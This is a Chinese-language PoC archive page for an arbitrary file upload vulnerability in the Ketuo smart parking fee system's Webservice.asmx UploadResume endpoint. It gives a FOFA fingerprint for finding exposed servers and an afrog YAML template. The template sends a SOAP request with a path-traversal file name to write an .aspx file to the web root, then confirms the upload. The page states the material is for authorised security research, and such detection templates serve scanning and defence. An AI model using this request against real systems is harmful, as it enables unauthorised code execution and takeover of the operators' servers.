---
title: 'ketuo-webservice-asmx-fileupload: 科拓全智能停车收费系统任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 科拓全智能停车收费系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ketuo-webservice-asmx-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/5kQyB5gAyPfUCGaSkXN_CGdFEBwfwdSlz2QzMHSWxaRA9UJJfBAGHFpk8vEv0q5ckEwgAAKKYMTY8roS5Ur_osmdZYdTbdL2qMaxsbPlJZi2eXiUf70CYprnlQHEiQEzLtNCIYk3w7UPG3AMqQ0xXoYf5yQtAA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FWebservice.asmx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.xtcaq.com/nd.jsp?id=8202
- https://cn-sec.com/archives/2790980.html
- https://www.ddpoc.com/DVB-2024-7110.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FWebservice.asmx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
---

# ketuo-webservice-asmx-fileupload: 科拓全智能停车收费系统任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5kQyB5gAyPfUCGaSkXN_CGdFEBwfwdSlz2QzMHSWxaRA9UJJfBAGHFpk8vEv0q5ckEwgAAKKYMTY8roS5Ur_osmdZYdTbdL2qMaxsbPlJZi2eXiUf70CYprnlQHEiQEzLtNCIYk3w7UPG3AMqQ0xXoYf5yQtAA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：科拓全智能停车收费系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

科拓全智能停车收费系统Webservice.asmx接口处存在任意文件上传漏洞，未经身份攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个web服务器。fofa: body="/KT_Css/qd_defaul.css"

## PoC

```yaml
id: ketuo-webservice-asmx-fileupload
info:
  name: 科拓全智能停车收费系统任意文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    科拓全智能停车收费系统Webservice.asmx接口处存在任意文件上传漏洞，未经身份攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个web服务器。
    fofa: body="/KT_Css/qd_defaul.css"
  reference:
    - https://blog.csdn.net/weixin_42207802/article/details/139002532
  tags: ketuo,科拓,fileupload
  created: 2025/03/05

set:
  randstr_url: randomLowercase(8)
  randstr_content: randomLowercase(8)
  base64_content: base64(string(randstr_content))
rules:
  r0:
    request:
      method: POST
      path: /Webservice.asmx
      headers:
        Content-Type: text/xml; charset=utf-8
        SOAPAction: "http://tempuri.org/UploadResume"
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <UploadResume xmlns="http://tempuri.org/">
              <ip>1</ip>
              <fileName>../../../../{{randstr_url}}.aspx</fileName>
              <fileFlow>{{base64_content}}</fileFlow>
              <tag>3</tag>
            </UploadResume>
          </soap:Body>
        </soap:Envelope>
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr_url}}.aspx
    expression: response.status == 200 && response.body == bytes(randstr_content)

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ketuo-webservice-asmx-fileupload-科拓全智能停车收费系统任意文件上传漏洞.yaml`](../../pocs/2025/2025_ketuo-webservice-asmx-fileupload-科拓全智能停车收费系统任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ketuo-webservice-asmx-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FWebservice.asmx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.xtcaq.com/nd.jsp?id=8202
- https://cn-sec.com/archives/2790980.html
- https://www.ddpoc.com/DVB-2024-7110.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F/%E7%A7%91%E6%8B%93%E5%85%A8%E6%99%BA%E8%83%BD%E5%81%9C%E8%BD%A6%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9FWebservice.asmx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
